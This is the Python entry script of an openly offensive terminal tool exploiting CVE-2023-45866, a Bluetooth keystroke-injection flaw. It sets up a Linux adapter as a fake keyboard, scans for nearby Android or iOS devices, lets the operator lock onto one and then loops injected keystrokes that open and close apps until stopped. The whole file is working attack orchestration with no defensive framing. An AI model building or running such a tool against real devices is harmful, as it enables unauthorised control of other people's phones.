#!/usr/bin/env python3
"""
main.py - CVE-2023-45866 HID keystroke injection, terminal tool.
Run as root on Linux with a dedicated BT adapter.
"""
import argparse, os, signal, sys, time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from text_banner import show_banner, warn, ok, err, info, color, RED, GREEN, CYAN, YELLOW
from core.system import is_root, ensure_deps, setup_adapter
from core.scanner import scan_devices, print_devices
from core.injector import Injector
from core.payloads import (android_open_close_loop, ios_open_close_loop,
                           ANDROID_APPS, IOS_APPS)

RUNNING = True
def _sigint(_s, _f):
    global RUNNING
    RUNNING = False
    warn("\nCtrl+C caught - shutting down...")

def pick(prompt, lo, hi):
    while True:
        v = input(prompt).strip()
        if v.isdigit() and lo <= int(v) <= hi:
            return int(v)
        err(f"enter a number {lo}-{hi}")

def main():
    show_banner()

    # ---- 1. root check ----
    if not is_root():
        err("must run as root (rooted android or linux host)")
        sys.exit(1)
    ok("running as root")
    ensure_deps()

    ap = argparse.ArgumentParser()
    ap.add_argument("-i", "--interface", default="hci0")
    args = ap.parse_args()
    iface = args.interface

    # ---- 2. platform choice ----
    print(color("\n  Target platform:", CYAN))
    print("   1) Android")
    print("   2) iPhone (iOS)")
    plat = pick("  choice > ", 1, 2)
    plat_name = "android" if plat == 1 else "ios"

    # ---- 3. adapter ----
    info(f"configuring {iface} as fake keyboard...")
    setup_adapter(iface, "Hi, My Name is Keyboard")
    ok("adapter ready")

    # ---- 4. scan ----
    while RUNNING:
        info(f"scanning on {iface} ({12}s)...")
        devices = scan_devices(iface)
        print_devices(devices)
        if devices:
            break
        warn("nothing found, rescanning...")

    print(color("  select target:", CYAN))
    idx = pick(f"  target # (1-{len(devices)}) > ", 1, len(devices))
    target = devices[idx - 1]
    ok(f"target locked: {target.mac} ({target.name})")

    # ---- 5. connect + loop ----
    signal.signal(signal.SIGINT, _sigint)
    inj = Injector(target.mac, iface)
    inj.register_profile()
    try:
        inj.connect()
    except Exception as e:
        err(f"connection failed: {e}")
        inj.unregister_profile()
        sys.exit(1)

    info("entering attack loop - press Ctrl+C to stop")
    print(color("  [*] press Ctrl+C to stop the loop\n", YELLOW))
    loop = android_open_close_loop if plat == 1 else ios_open_close_loop
    try:
        while RUNNING:
            loop(inj)
    except (BrokenPipeError, OSError) as e:
        warn(f"connection lost: {e}")
    except KeyboardInterrupt:
        pass
    finally:
        inj.close()
        inj.unregister_profile()
        info("disconnected, profile unregistered - done")

if __name__ == "__main__":
    main()